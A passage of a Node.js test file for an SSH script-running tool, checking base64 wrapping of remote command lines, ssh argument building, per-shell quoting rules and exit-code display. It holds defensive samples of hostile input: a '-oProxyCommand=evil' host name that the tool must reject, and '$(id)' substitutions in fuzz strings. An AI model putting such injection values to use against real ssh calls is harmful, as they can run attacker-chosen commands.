// Plain-node tests for scripts: the file they are kept in, and how one gets to a server and runs there.
// The shell text is really run, by every shell that is installed.  npm test
const assert = require('assert');
const cp = require('child_process');
const fs = require('fs');
const os = require('os');
const path = require('path');
const e = require('../out/scriptEngine');
const m = require('../out/scriptsModel');
const t = require('../out/scriptTypes');

let n = 0;
const test = (name, fn) => { fn(); n++; console.log('  ok  ' + name); };

const POSIX = process.platform !== 'win32';
const has = cmd => cp.spawnSync(process.platform === 'win32' ? 'where' : 'which', [cmd]).status === 0;
const found = new Map();
const where = cmd => found.get(cmd) ?? found.set(cmd, cp.execFileSync('sh', ['-c', `command -v ${cmd}`]).toString().trim()).get(cmd);
const ROOT = POSIX && process.getuid() === 0;

/** A made-up system, the way osProbe decodes an `os=` value. */
const sys = (family, distro, version, pm, init = '', shell = 'bash') => ({ family, distro, version, pm, pmSupported: true, arch: 'x64', init, shell, platform: '' });
const UBUNTU = sys('linux', 'ubuntu', '24.04', 'apt', 'systemd');
const ROCKY = sys('linux', 'rocky', '9.4', 'dnf', 'systemd');
const CENTOS7 = sys('linux', 'centos', '7', 'yum', 'systemd');
const ALPINE = sys('linux', 'alpine', '3.20', 'apk', 'openrc', 'ash');
const MACOS = sys('macos', 'macos', '15.1', 'brew', 'launchd', 'zsh');
const FREEBSD = sys('freebsd', 'freebsd', '14.1', 'pkg', 'rc', 'sh');
const WINDOWS = sys('windows', 'windows', '10.0.26100', 'winget', 'windows', 'cmd');

const script = (over = {}) => ({ id: 's_test', name: 'Test', body: '', updated: 1, ...over });

/** Runs a line the way sshd does: `<login shell> -c <line>`. No terminal, so the payloads are built with tty: false. */
const run = (line, { shell = 'sh', env = {}, cwd } = {}) => {
  const r = cp.spawnSync(shell, ['-c', line], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'], env: { ...process.env, ...env }, cwd, timeout: 30000 });
  return { status: r.status, out: r.stdout, err: r.stderr };
};
const payloadFor = (text, o = {}) => e.buildPayload(text, { mode: 'session', family: 'linux', tty: false, ...o });
/** The line a new connection gets. It always ends with 0: the script shows its own result. */
const connectLine = (text, o = {}) => e.remoteLine(payloadFor(text, o));
/** The same payload in the form that is typed into an open session, which ends with the script's own status: so a test can see it. */
const lineFor = (text, o = {}) => e.remoteLine(payloadFor(text, o), { session: true });
const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'sshm-scripts-'));
const FINISHED = code => `\nFinished (exit code ${code}). Press Enter to close.\n`;

/** A folder to put first on PATH, with a stand-in for sudo that notes how it was called and then just runs its arguments. */
const fakeSudo = dir => {
  const bin = path.join(dir, 'bin');
  fs.mkdirSync(bin);
  fs.writeFileSync(path.join(bin, 'sudo'), '#!/bin/sh\necho "$*" >> "$SUDO_LOG"\nwhile [ "$1" = -u ]; do shift; shift; done\nexec "$@"\n', { mode: 0o755 });
  const log = path.join(dir, 'sudo.log');
  return { env: { PATH: bin + path.delimiter + process.env.PATH, SUDO_LOG: log }, calls: () => (fs.existsSync(log) ? fs.readFileSync(log, 'utf8').split('\n').filter(Boolean) : []) };
};

/** A login shell that only says where it started. */
const fakeShell = dir => {
  const file = path.join(dir, 'login-shell');
  fs.writeFileSync(file, '#!/bin/sh\necho "LOGIN in $(pwd -P) with $*"\n', { mode: 0o755 });
  return file;
};

// ---------------------------------------------------------------- the transport

const NASTY = `x=1
echo "it's \\"quoted\\" $x" | tr a-z A-Z
cat <<EOT
hello $x from $(echo sub) \`echo tick\` é ü 日本 ! % \\\\ {{.Names}}
EOT
printf '%s\\n' 'single $x "double" \`tick\` \\n'
# a comment with ' one quote
false
`;
const NASTY_OUT = `IT'S "QUOTED" 1
hello 1 from sub tick é ü 日本 ! % \\ {{.Names}}
single $x "double" \`tick\` \\n
`;

test('the one line has no character a shell could act on, and says what it carries', () => {
  const line = connectLine(NASTY, { mode: 'close' });
  assert.match(line, /^exec sh -c 'trap : INT; echo [A-Za-z0-9+/=]+ \| \(base64 -d 2>\/dev\/null \|\| base64 -D 2>\/dev\/null \|\| openssl base64 -d -A\) \| sh; exit 0'$/);
  assert.ok(!/["$`\\!%\n\r]/.test(line));
  const session = e.remoteLine('echo hi', { session: true });
  assert.match(session, /^sh -c 'echo [A-Za-z0-9+/=]+ \| [^']* \| sh'$/, 'typed into an open session there is no exec and no exit: the session must survive, and its status is the script\'s');
  assert.strictEqual(Buffer.from(session.split(' ')[3], 'base64').toString(), 'echo hi\n');
});

test('the one line is safe for a few hundred random scripts, with every kind of wrapping', () => {
  let seed = 20261123;
  const rnd = max => { seed = (seed * 1664525 + 1013904223) >>> 0; return seed % max; };
  const alphabet = ['"', '$', '`', '\\', '!', '%', '\n', '\r\n', "'", ' ', '\t', ';', '|', '&', '(', ')', '{', '}', '<', '>', '#', '~', '*', 'é', '日', '😀', '\0', 'a', 'Z', '0', '=', '-', '$(', '${', '<<EOF\n', '{{x}}'];
  const modes = ['stay', 'close', 'session'];
  const shebangs = ['', '', '#!/bin/bash\n', '#!/usr/bin/env python3\n', '#!/bin/sh -e\n', '#!/opt/odd dir/perl "x"\n'];
  for (let i = 0; i < 400; i++) {
    let text = shebangs[rnd(shebangs.length)];
    for (let k = rnd(60); k >= 0; k--) {
      text += alphabet[rnd(alphabet.length)];
    }
    const o = { mode: modes[rnd(3)], family: 'linux', root: rnd(3) === 0, runAs: rnd(5) === 0 ? 'postgres' : undefined, brew: rnd(6) === 0, cd: rnd(4) === 0 ? "/srv/my app's" : undefined, tty: rnd(2) === 0 };
    const line = e.remoteLine(e.buildPayload(text, o), { session: o.mode === 'session' });
    assert.ok(!/["$`\\!%\x00-\x1f\x7f]/.test(line), `unsafe character in the line for script ${i}`);
    assert.ok(!/["$`\\!%\x00-\x1f\x7f]/.test(e.windowsLine(text, o.mode)), `unsafe character in the Windows line for script ${i}`);
  }
});

test('ssh gets the line as one argument, after "--", and a name that looks like an option is refused', () => {
  const line = lineFor('uptime');
  assert.deepStrictEqual(e.sshArgs('store-web-1', undefined, line), ['-t', '--', 'store-web-1', line]);
  assert.deepStrictEqual(e.sshArgs('store-web-1', '/home/me/my config', line, { remoteCommandNone: true }),
    ['-t', '-F', '/home/me/my config', '-o', 'RemoteCommand=none', '--', 'store-web-1', line]);
  assert.strictEqual(e.sshArgs('store-web-1', undefined, line, { tty: false })[0], '-T');
  assert.throws(() => e.sshArgs('-oProxyCommand=evil', undefined, line), /must not be empty or start with a dash/);
  assert.throws(() => e.sshArgs('', undefined, line));
  const args = e.sshArgs('store-web-1', undefined, line).join('\n');
  assert.ok(!/StrictHostKeyChecking|BatchMode/.test(args), 'it never changes how host keys are trusted');
});

test('a line that is too long is refused in plain words', () => {
  const long = 'x'.repeat(30001);
  assert.strictEqual(e.lineTooLong(long, 'win32'), true, 'Windows starts a program with at most 32 767 characters');
  assert.strictEqual(e.lineTooLong(long, 'darwin'), false);
  assert.strictEqual(e.lineTooLong(long, 'linux', WINDOWS), true, 'cmd on a Windows server reads 8191 characters');
  assert.strictEqual(e.lineTooLong('x'.repeat(9000), 'linux', { ...WINDOWS, shell: 'powershell' }), false);
  assert.strictEqual(e.lineTooLong('x'.repeat(128001), 'linux'), true, 'one argument on Linux is under 128 KiB');
  assert.match(e.lineProblem(long, 'win32'), /too long to send from a Windows computer/);
  assert.strictEqual(e.lineProblem('uptime', 'win32'), undefined);
  // the biggest script allowed still fits, also with the double wrapping of root
  const biggest = 'echo 1234567\n'.repeat(Math.floor(e.MAX_SCRIPT_BYTES / 13));
  assert.strictEqual(e.lineTooLong(e.runLine(biggest, { mode: 'close', family: 'linux', root: true, cd: '/srv/app' }), 'linux'), false);
});

test('a Windows server gets PowerShell with the text as base64 of UTF-16', () => {
  const text = 'Get-Service | Where-Object { $_.Status -eq "Running" }\r\nWrite-Host \'é 100%\'';
  const decode = line => Buffer.from(line.split(' ').pop(), 'base64').toString('utf16le');
  const session = e.windowsLine(text, 'session');
  assert.match(session, /^powershell\.exe -NoProfile -EncodedCommand [A-Za-z0-9+/=]+$/);
  assert.strictEqual(decode(session), text.replace('\r\n', '\n'));
  assert.match(e.windowsLine(text, 'stay'), /^powershell\.exe -NoExit -EncodedCommand /);
  assert.match(decode(e.windowsLine(text, 'close')), /Write-Host 'é 100%'\nWrite-Host ''; \$null = Read-Host 'Finished\. Press Enter to close'\n$/);
  assert.ok(!e.windowsLine(text, 'close').includes('NonInteractive'), 'with -NonInteractive the wait for Enter would fail');
  assert.strictEqual(e.runLine(text, { mode: 'stay', family: 'windows' }), e.windowsLine(text, 'stay'));
  assert.throws(() => e.buildPayload(text, { mode: 'stay', family: 'windows' }), /PowerShell/);
});

test('typing into an open session: one simple line as it is, everything else as the one line', () => {
  const unix = { family: 'linux' };
  assert.strictEqual(e.sessionLine('  df -h\n', unix), 'df -h');
  assert.strictEqual(e.sessionLine('if ! test -f /etc/x; then echo no; fi', unix), 'if ! test -f /etc/x; then echo no; fi');
  // a few plain commands, one a line: one line that reads the same, with "; " between them
  assert.strictEqual(e.sessionLine('cd /tmp\nls', unix), 'cd /tmp; ls');
  assert.match(e.sessionLine('cd /tmp\nif [ -d x ]; then ls x; fi', unix), /^sh -c 'echo /, 'a block is not a list of plain commands');
  assert.match(e.sessionLine('apt update', { ...unix, root: true }), /^sh -c 'echo /, 'root needs the wrapping');
  assert.match(e.sessionLine('psql -l', { ...unix, runAs: 'postgres' }), /^sh -c 'echo /);
  assert.strictEqual(e.sessionLine('brew upgrade', { family: 'macos', root: true, brew: true }), 'brew upgrade', 'Homebrew never runs as root');
  assert.match(e.sessionLine('echo a\tb', unix), /^sh -c 'echo /, 'a tab would start completion');
  assert.match(e.sessionLine('echo hi!there', unix), /^sh -c 'echo /, '!there would recall history');
  // a character the terminal would act on or draw as something else: U+009B is ESC [ in one character, U+202E turns the text around
  for (const hidden of ['\u0080', '\u0085', '\u009b', '\u009f', '\u2028', '\u2029', '\u202a', '\u202e', '\u2066', '\u2069']) {
    const code = 'U+' + hidden.codePointAt(0).toString(16).toUpperCase().padStart(4, '0');
    for (const shell of ['bash', 'zsh', undefined]) {
      assert.match(e.sessionLine(`echo shown${hidden}2K`, { ...unix, shell }), /^sh -c 'echo /, `${code} is not typed as it is (shell ${shell})`);
    }
    assert.match(e.sessionLine(`Get-Date -Format${hidden}o`, { family: 'windows', shell: 'powershell' }), /^powershell\.exe /, `${code}, Windows`);
  }
  assert.strictEqual(e.sessionLine('echo مرحبا', { ...unix, shell: 'bash' }), 'echo مرحبا', 'text in Arabic is typed as it is');
  assert.match(e.sessionLine('for f in *; do echo $f; done', { ...unix, shell: 'fish' }), /^sh -c 'echo /, 'fish does not read sh');
  assert.match(e.sessionLine('for f in *; do echo $f; done', { ...unix, shell: 'tcsh' }), /^sh -c 'echo /);
  assert.strictEqual(e.sessionLine('uptime', { ...unix, shell: 'zsh' }), 'uptime');
  // zsh at a prompt is not sh: a comment, a pattern that matches nothing and `=word` mean something else there
  for (const differs of ['echo free # how much is left', 'ls /etc/sudoers.d/* 2>/dev/null', 'echo is it? [y]', 'echo a =x', 'ls ~deploy', 'grep ^root /etc/passwd']) {
    assert.match(e.sessionLine(differs, { ...unix, shell: 'zsh' }), /^sh -c 'echo /, `zsh would not read this as sh does: ${differs}`);
    assert.match(e.sessionLine(differs, { family: 'unknown' }), /^sh -c 'echo /, `a shell that is not known may be zsh: ${differs}`);
    assert.strictEqual(e.sessionLine(differs, { ...unix, shell: 'bash' }), differs);
    assert.strictEqual(e.sessionLine(differs, { ...unix, shell: 'dash' }), differs);
  }
  // … and so do a $variable (zsh does not split it into words, and reads 010 as ten), a name that zsh keeps for itself
  // (path, status, USERNAME), and = at the start of a word after ; & | (
  for (const differs of ['x="a b c"; for i in $x; do echo "<$i>"; done', 'pids="1 2"; kill -0 $pids', 'opts="-l -a"; ls $opts /dev/null', 'path=/var/log; ls $path | head -2',
    'status=$(echo ok); echo "result: $status"', 'USERNAME=deploy; echo "user is $USERNAME"', 'echo a;=ls', 'echo a|=cat', 'true&&=ls', '(=ls)', 'echo $((010 + 1))', 'echo hi | read y; echo $y',
    'x=1; echo "$x" | wc -c && date', 'path=/tmp', 'echo ok; status=fine']) {
    for (const shell of ['zsh', '', 'unknown', undefined]) {
      assert.match(e.sessionLine(differs, { ...unix, shell }), /^sh -c 'echo /, `zsh would not read this as sh does (shell ${shell}): ${differs}`);
    }
    assert.strictEqual(e.sessionLine(differs, { ...unix, shell: 'bash' }), differs);
    assert.strictEqual(e.sessionLine(differs, { ...unix, shell: 'dash' }), differs);
  }
  for (const same of ['uptime', 'df -h /', 'ls -la --color=auto /var/log', 'systemctl status nginx | head -20', 'journalctl -u ssh -n 50 --no-pager', 'docker ps -a && docker images']) {
    assert.strictEqual(e.sessionLine(same, { ...unix, shell: 'zsh' }), same, `zsh reads this as sh does: ${same}`);
    assert.strictEqual(e.sessionLine(same, { family: 'unknown' }), same);
  }
  // a shell without line editing keeps 1024 bytes of a typed line
  const long = 'echo ' + 'x'.repeat(995);
  assert.strictEqual(e.sessionLine(long, { ...unix, shell: 'bash' }), long, '1000 characters are typed as they are');
  assert.match(e.sessionLine(long + 'x', { ...unix, shell: 'bash' }), /^sh -c 'echo /);
  // … bytes, not characters: 600 Arabic characters are about 1100 bytes
  const arabic = ('echo ' + 'مرحبا '.repeat(120)).slice(0, 594) + ' END-ok';
  assert.ok(arabic.length === 601 && Buffer.byteLength(arabic) > 1024);
  assert.match(e.sessionLine(arabic, { ...unix, shell: 'bash' }), /^sh -c 'echo /, 'typed as it is, a shell without line editing would get the first 1024 bytes');
  const short = arabic.slice(0, 500);
  assert.ok(Buffer.byteLength(short) <= 1000);
  assert.strictEqual(e.sessionLine(short, { ...unix, shell: 'bash' }), short);
  // the longest line that is typed at all: dash and ksh on a Mac have no line editing, so the terminal's 1024 bytes are the limit
  assert.strictEqual(e.sessionLineMax({ family: 'linux', shell: 'dash' }), 4000);
  assert.strictEqual(e.sessionLineMax({ family: 'macos', shell: 'zsh' }), 4000);
  assert.strictEqual(e.sessionLineMax({ family: 'macos', shell: 'dash' }), 1000);
  assert.strictEqual(e.sessionLineMax({ family: 'macos', shell: 'ksh' }), 1000);
  assert.strictEqual(e.sessionLineMax(undefined), 4000);
  assert.strictEqual(e.sessionLine('Get-Date', { family: 'windows', shell: 'powershell' }), 'Get-Date');
  assert.match(e.sessionLine('Get-Date', { family: 'windows', shell: 'cmd' }), /^powershell\.exe -NoProfile -EncodedCommand /);
  assert.match(e.sessionLine('Get-Date\nGet-Host', { family: 'windows', shell: 'pwsh' }), /^powershell\.exe /);
  assert.strictEqual(e.runLine('uptime', { mode: 'session', family: 'linux' }), 'uptime');
});

test('on a Mac, a script finds what Homebrew and Docker installed, also when it is not the Homebrew text', () => {
  const onPath = 'PATH="$PATH:/opt/homebrew/bin:/usr/local/bin:/home/linuxbrew/.linuxbrew/bin"\nexport PATH\n';
  // a login without a terminal profile has neither folder on PATH, so `docker ps` in a user's own script would not be found
  for (const mode of ['close', 'stay']) {
    assert.ok(e.buildPayload('docker ps', { mode, family: 'macos', tty: false }).startsWith(onPath), mode);
    assert.ok(e.buildPayload('id -u', { mode, family: 'macos', root: true, tty: false }).startsWith(onPath), `${mode}, as root`);
    assert.ok(!e.buildPayload('docker ps', { mode, family: 'linux', tty: false }).includes('/opt/homebrew'), `${mode}, not on Linux`);
    // a system that is not known yet may be a Mac: the server says so itself, and only then are the folders added
    const unknown = e.buildPayload('docker ps', { mode, family: 'unknown', tty: false });
    assert.ok(unknown.startsWith('case "$(uname -s 2>/dev/null)" in Darwin) PATH="$PATH:/opt/homebrew/bin:/usr/local/bin:/home/linuxbrew/.linuxbrew/bin"; export PATH ;; esac\n'), `${mode}, system not known`);
  }
  assert.ok(!payloadFor('docker ps\ndocker images', { family: 'unknown' }).includes('/opt/homebrew'), 'an open session keeps its own PATH');
  // a session that is already open has the PATH of its own shell: nothing is added to what is typed there
  assert.ok(!payloadFor('docker ps\ndocker images', { family: 'macos' }).includes('/opt/homebrew'));
  assert.strictEqual(e.sessionLine('docker ps', { family: 'macos', shell: 'zsh' }), 'docker ps');
  // the Homebrew text gets it everywhere, as before
  assert.ok(payloadFor('brew list', { family: 'macos', brew: true }).startsWith(onPath));
  if (process.platform !== 'win32') {
    // the folders come last, so nothing of the system's own is replaced
    const r = run(connectLine('echo "$PATH"', { mode: 'close', family: 'macos' }), { env: { PATH: '/usr/bin:/bin' } });
    assert.match(r.out, /^\/usr\/bin:\/bin:\/opt\/homebrew\/bin:\/usr\/local\/bin:\/home\/linuxbrew\/\.linuxbrew\/bin\n/);
    // before Detect System the same script finds the same programs on a Mac, and nothing changes anywhere else
    const mac = process.platform === 'darwin';
    const before = run(connectLine('echo "$PATH"', { mode: 'close', family: 'unknown' }), { env: { PATH: '/usr/bin:/bin' } });
    assert.match(before.out, mac ? /^\/usr\/bin:\/bin:\/opt\/homebrew\/bin:\/usr\/local\/bin:\/home\/linuxbrew\/\.linuxbrew\/bin\n/ : /^\/usr\/bin:\/bin\n/);
    // … also when the script has a text of its own for macOS, which is then chosen on the server
    const perSystem = { id: 's_p', name: 'p', body: 'echo "other $PATH"', variants: { macos: 'echo "mac $PATH"' }, updated: 1 };
    const chosen = run(connectLine(e.resolveBody(perSystem, undefined).text, { mode: 'close', family: 'unknown' }), { env: { PATH: '/usr/bin:/bin' } });
    assert.match(chosen.out, mac ? /^mac \/usr\/bin:\/bin:\/opt\/homebrew\/bin:/ : /^other \/usr\/bin:\/bin\n/);
  }
});

test('the #! line picks the interpreter', () => {
  assert.deepStrictEqual(e.interpreterOf('echo hi'), { program: 'sh', args: [], pipe: true });
  assert.deepStrictEqual(e.interpreterOf('#!/bin/bash\necho hi'), { program: '/bin/bash', args: [], pipe: true });
  assert.deepStrictEqual(e.interpreterOf('#!/bin/sh -eu\r\necho hi'), { program: '/bin/sh', args: ['-eu'], pipe: true });
  assert.deepStrictEqual(e.interpreterOf('#! /usr/bin/env zsh\necho hi'), { program: 'zsh', args: [], pipe: true });
  assert.deepStrictEqual(e.interpreterOf('#!/usr/bin/env -S python3 -u\nprint(1)'), { program: 'python3', args: ['-u'], pipe: false });
  assert.deepStrictEqual(e.interpreterOf('#!/usr/bin/perl -w\nprint 1'), { program: '/usr/bin/perl', args: ['-w'], pipe: false });
  assert.deepStrictEqual(e.interpreterOf('#!/usr/bin/fish\necho hi'), { program: '/usr/bin/fish', args: [], pipe: false }, 'fish does not read sh, so it gets a file');
  assert.deepStrictEqual(e.interpreterOf('# just a comment\necho hi'), { program: 'sh', args: [], pipe: true });
  assert.deepStrictEqual(e.interpreterOf('#!/usr/bin/env\necho hi'), { program: 'sh', args: [], pipe: true });
});

test('a command line for a local shell that is not known: plain double quotes, or nothing at all', () => {
  const line = lineFor(NASTY, { mode: 'stay' });
  assert.strictEqual(e.localCommandLine(e.sshArgs('store-web-1', undefined, 'uptime')), 'ssh -t -- store-web-1 uptime');
  assert.strictEqual(e.localCommandLine(e.sshArgs('store-web-1', '/home/me/my config', line, { remoteCommandNone: true })),
    `ssh -t -F "/home/me/my config" -o RemoteCommand=none -- store-web-1 "${line}"`);
  assert.strictEqual(e.localCommandLine(['-F', 'C:\\Users\\me\\.ssh\\config two', 'x']), 'ssh -F "C:\\Users\\me\\.ssh\\config two" x');
  assert.strictEqual(e.localCommandLine(['']), 'ssh ""');
  for (const bad of ['a"b', 'a$b', 'a`b', 'a!b', 'a%b', 'a\nb', 'a\tb', 'C:\\dir\\', '\\\\server\\share', 'a\\"b', 'a\\$b']) {
    assert.strictEqual(e.localCommandLine(['-F', bad, 'x']), undefined, `${JSON.stringify(bad)} cannot be passed safely`);
  }
});

test('the program a terminal runs: ssh itself on a Windows computer, a few lines of sh around ssh everywhere else', () => {
  const args = e.sshArgs('store-web-1', '/home/me/my config', lineFor(NASTY, { mode: 'stay' }), { remoteCommandNone: true });
  assert.deepStrictEqual(e.terminalProgram(args, 'win32'), { shellPath: 'ssh', shellArgs: args });
  for (const platform of ['darwin', 'linux', 'freebsd']) {
    const p = e.terminalProgram(args, platform);
    assert.strictEqual(p.shellPath, '/bin/sh');
    assert.deepStrictEqual([p.shellArgs[0], p.shellArgs[2], p.shellArgs.slice(3)], ['-c', 'ssh', args], 'the arguments of ssh are handed through as they are');
    assert.match(p.shellArgs[1], /\nssh "\$@"\n/);
    assert.ok(!/sudo|StrictHostKeyChecking/.test(p.shellArgs[1]));
  }
  assert.notStrictEqual(e.terminalProgram(args, 'linux').shellArgs.slice(3), args, 'a copy: the caller keeps its own list');
});

if (POSIX) {
  const SHELLS = ['sh', 'bash', 'zsh', 'dash', 'ksh', 'csh', 'tcsh'].filter(has);

  test('the lines around ssh hand every argument through, end with 0 whatever ssh said, and keep a failed connection on screen', () => {
    const dir = tmp();
    try {
      const bin = path.join(dir, 'bin');
      fs.mkdirSync(bin);
      const seen = path.join(dir, 'args.json');
      // a stand-in for ssh: notes what it was given, says something, and ends the way it is told to
      fs.writeFileSync(path.join(bin, 'ssh'), `#!${process.execPath}\nrequire('fs').writeFileSync(${JSON.stringify(seen)}, JSON.stringify(process.argv.slice(2)));\nprocess.stdout.write('from ssh\\n');\nprocess.exit(Number(process.env.FAKE_EXIT || 0));\n`, { mode: 0o755 });
      const args = e.sshArgs('store-web-1', '/home/me/my config', lineFor(NASTY, { mode: 'stay' }), { remoteCommandNone: true });
      const p = e.terminalProgram(args, process.platform);
      const start = (env, input, program = p.shellPath) => {
        const r = cp.spawnSync(program, p.shellArgs, { encoding: 'utf8', input, env: { ...process.env, PATH: bin + path.delimiter + process.env.PATH, ...env }, timeout: 30000 });
        return { status: r.status, out: r.stdout, err: r.stderr };
      };
      for (const program of [p.shellPath, ...['dash', 'bash', 'ksh'].filter(has).map(where)]) {
        fs.rmSync(seen, { force: true });
        assert.deepStrictEqual(start({}, '', program), { status: 0, out: 'from ssh\n', err: '' }, program);
        assert.deepStrictEqual(JSON.parse(fs.readFileSync(seen, 'utf8')), args, `no shell read the line (${program})`);
        // a script that failed: its own ending showed the result, the terminal just closes
        assert.deepStrictEqual(start({ FAKE_EXIT: '3' }, '', program), { status: 0, out: 'from ssh\n', err: '' }, program);
        assert.deepStrictEqual(start({ FAKE_EXIT: '130' }, '', program), { status: 0, out: 'from ssh\n', err: '' }, program);
        // ssh could not connect: what it said stays until Enter
        assert.deepStrictEqual(start({ FAKE_EXIT: '255' }, '\n', program),
          { status: 0, out: 'from ssh\n\nThe connection ended with an error (see above). Press Enter to close.', err: '' }, program);
      }
      // no ssh on this computer: said in plain words instead of "command not found"
      const empty = path.join(dir, 'empty');
      fs.mkdirSync(empty);
      const none = cp.spawnSync(p.shellPath, p.shellArgs, { encoding: 'utf8', input: '\n', env: { ...process.env, PATH: empty }, timeout: 30000 });
      assert.deepStrictEqual([none.status, none.stdout, none.stderr],
        [0, 'The ssh program was not found on this computer. Install the OpenSSH client and try again.\nPress Enter to close.', '']);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  test(`a script with quotes, dollars, a here-document and unicode runs the same under ${SHELLS.join(', ')}`, () => {
    const line = connectLine(NASTY, { mode: 'close' });
    for (const shell of SHELLS) {
      const r = run(line, { shell });
      assert.strictEqual(r.out, NASTY_OUT + FINISHED(1), `output under ${shell}: the failing last command is the result shown`);
      assert.strictEqual(r.status, 0, `the connection itself ends with 0 under ${shell}`);
      assert.strictEqual(r.err, '', `nothing on stderr under ${shell}`);
    }
    for (const shell of SHELLS) {
      const r = run(lineFor(NASTY), { shell });
      assert.deepStrictEqual([r.out, r.status], [NASTY_OUT, 1], `typed into a ${shell} session`);
    }
  });

  test('a script that ends with 255 is not taken for a connection that failed', () => {
    const dir = tmp();
    try {
      for (const shell of SHELLS) {
        for (const code of [3, 255]) {
          const r = run(connectLine(`echo ran\nexit ${code}`, { mode: 'close' }), { shell });
          assert.deepStrictEqual([r.out, r.status, r.err], ['ran\n' + FINISHED(code), 0, ''], `exit ${code} under ${shell}`);
        }
        // "stay": the login shell that follows may end with 255 too (the last thing typed there was a failed ssh)
        fs.writeFileSync(path.join(dir, 'login-255'), '#!/bin/sh\necho login\nexit 255\n', { mode: 0o755 });
        const r = run(connectLine('echo ran', { mode: 'stay' }), { shell, env: { SHELL: path.join(dir, 'login-255') } });
        assert.deepStrictEqual([r.out, r.status], ['ran\nlogin\n', 0], `stay under ${shell}`);
      }
      // typed into an open session the status is the script's own: there is no ssh to misread it
      assert.strictEqual(run(lineFor('exit 255')).status, 255);
      // through the lines around ssh (the stand-in runs the line the way sshd would): nothing is added to what the script showed
      const bin = path.join(dir, 'bin');
      fs.mkdirSync(bin);
      fs.writeFileSync(path.join(bin, 'ssh'), '#!/bin/sh\nfor a in "$@"; do line=$a; done\nexec sh -c "$line"\n', { mode: 0o755 });
      const p = e.terminalProgram(e.sshArgs('store-web-1', undefined, connectLine('exit 255', { mode: 'close' })), process.platform);
      const r = cp.spawnSync(p.shellPath, p.shellArgs, { encoding: 'utf8', input: '', env: { ...process.env, PATH: bin + path.delimiter + process.env.PATH }, timeout: 30000 });
      assert.deepStrictEqual([r.status, r.stdout, r.stderr], [0, FINISHED(255), '']);
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  test('random text comes out exactly as it went in', () => {
    let seed = 7;
    const rnd = max => { seed = (seed * 1664525 + 1013904223) >>> 0; return seed % max; };
    const alphabet = ['"', '$', '`', '\\', '!', '%', '\n', "'", ' ', '\t', ';', '|', '&', '(', ')', '<', '>', '#', '*', 'é', '日', '😀', 'a', '$(id)', '${HOME}', '\\n', '{{x}}'];
    const dir = tmp();
    try {
      const sudo = fakeSudo(dir);
      for (let i = 0; i < 30; i++) {
        let data = '';
        for (let k = rnd(40); k >= 0; k--) {
          data += alphabet[rnd(alphabet.length)];
        }
        const text = `printf '%s' '${data.replace(/'/g, `'\\''`)}'`;
        const o = i % 3 === 1 ? { root: true } : i % 3 === 2 ? { runAs: 'postgres' } : {};
        const r = run(lineFor(text, o), { env: sudo.env });
        assert.deepStrictEqual([r.out, r.status], [data, 0], `random script ${i}`);
      }
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  test('"close" shows the exit code also when the script calls exit, stops on set -e or has a syntax error', () => {
    let r = run(lineFor('echo one\n[ -f /nonexistent ] || exit 3\necho two', { mode: 'close' }));
    assert.deepStrictEqual([r.out, r.status], ['one\n' + FINISHED(3), 3]);
    r = run(lineFor('set -eu\necho one\nfalse\necho two', { mode: 'close' }));
    assert.deepStrictEqual([r.out, r.status], ['one\n' + FINISHED(1), 1]);
    r = run(lineFor('echo one\nif then (', { mode: 'close' }));
    assert.match(r.out, /\nFinished \(exit code \d+\)\. Press Enter to close\.\n$/, 'the result is shown, not a window that just closes');
    assert.notStrictEqual(r.status, 0);
    assert.match(r.err, /syntax error/i);
    // bash as sh says 258 for a syntax error: what is shown is the status a caller sees
    assert.strictEqual(Number(/exit code (\d+)/.exec(r.out)[1]), r.status);
    r = run(lineFor('exit 258', { mode: 'close' }));
    assert.deepStrictEqual([r.out, r.status], [FINISHED(2), 2]);
    r = run(lineFor('echo fine', { mode: 'close' }));
    assert.deepStrictEqual([r.out, r.status], ['fine\n' + FINISHED(0), 0]);
    // a script that ends in a comment or in a backslash does not swallow what follows it
    r = run(lineFor('echo a # the end', { mode: 'close' }));
    assert.deepStrictEqual([r.out, r.status], ['a\n' + FINISHED(0), 0]);
    r = run(lineFor('echo b \\', { mode: 'close' }));
    assert.deepStrictEqual([r.out, r.status], ['b\n' + FINISHED(0), 0]);
    // nothing but comments is still a script
    r = run(lineFor('#!/bin/sh\n# nothing to do yet\n', { mode: 'close' }));
    assert.deepStrictEqual([r.out, r.status, r.err], [FINISHED(0), 0, '']);
    r = run(lineFor('', { mode: 'close' }));
    assert.deepStrictEqual([r.out, r.status, r.err], [FINISHED(0), 0, '']);
    // the script's own EXIT trap still runs
    r = run(lineFor("trap 'echo cleaned' EXIT\necho work", { mode: 'close' }));
    assert.deepStrictEqual([r.out, r.status], ['work\n' + FINISHED(0) + 'cleaned\n', 0]);
  });

  test('"stay" starts the login shell in the folder the script left, also after exit', () => {
    const dir = tmp();
    try {
      const shell = fakeShell(dir);
      const target = path.join(dir, "my app's");
      fs.mkdirSync(target);
      const real = fs.realpathSync(target);
      const cd = `cd '${target.replace(/'/g, `'\\''`)}'`;
      let r = run(lineFor(`${cd}\necho ran`, { mode: 'stay' }), { env: { SHELL: shell } });
      assert.deepStrictEqual([r.out, r.status], [`ran\nLOGIN in ${real} with -l\n`, 0]);
      r = run(lineFor(`${cd}\nexit 4\necho no`, { mode: 'stay' }), { env: { SHELL: shell } });
      assert.strictEqual(r.out, `LOGIN in ${real} with -l\n`, 'exit in the script does not end the session');
      // the host's remote folder: the script and the login shell both start there
      r = run(lineFor('basename "$(pwd)"', { mode: 'stay', cd: target }), { env: { SHELL: shell } });
      assert.strictEqual(r.out, `my app's\nLOGIN in ${real} with -l\n`);
      r = run(lineFor('pwd -P', { mode: 'close', cd: target, root: true }), { env: fakeSudo(dir).env });
      assert.strictEqual(r.out, real + '\n' + FINISHED(0), 'a root script starts there too');
      // a root script on a login that is root already runs right there (the stand-in `id` says 0): no sudo, and cd carries over
      const sudo = fakeSudo(fs.mkdtempSync(path.join(dir, 'root-')));
      fs.writeFileSync(path.join(path.dirname(sudo.env.SUDO_LOG), 'bin', 'id'), '#!/bin/sh\necho 0\n', { mode: 0o755 });
      r = run(lineFor(`${cd}\nv=1\necho "ran $v" | tr a-z A-Z\nexit 2`, { mode: 'stay', root: true }), { env: { ...sudo.env, SHELL: shell } });
      assert.deepStrictEqual([r.out, r.err], [`RAN 1\nLOGIN in ${real} with -l\n`, '']);
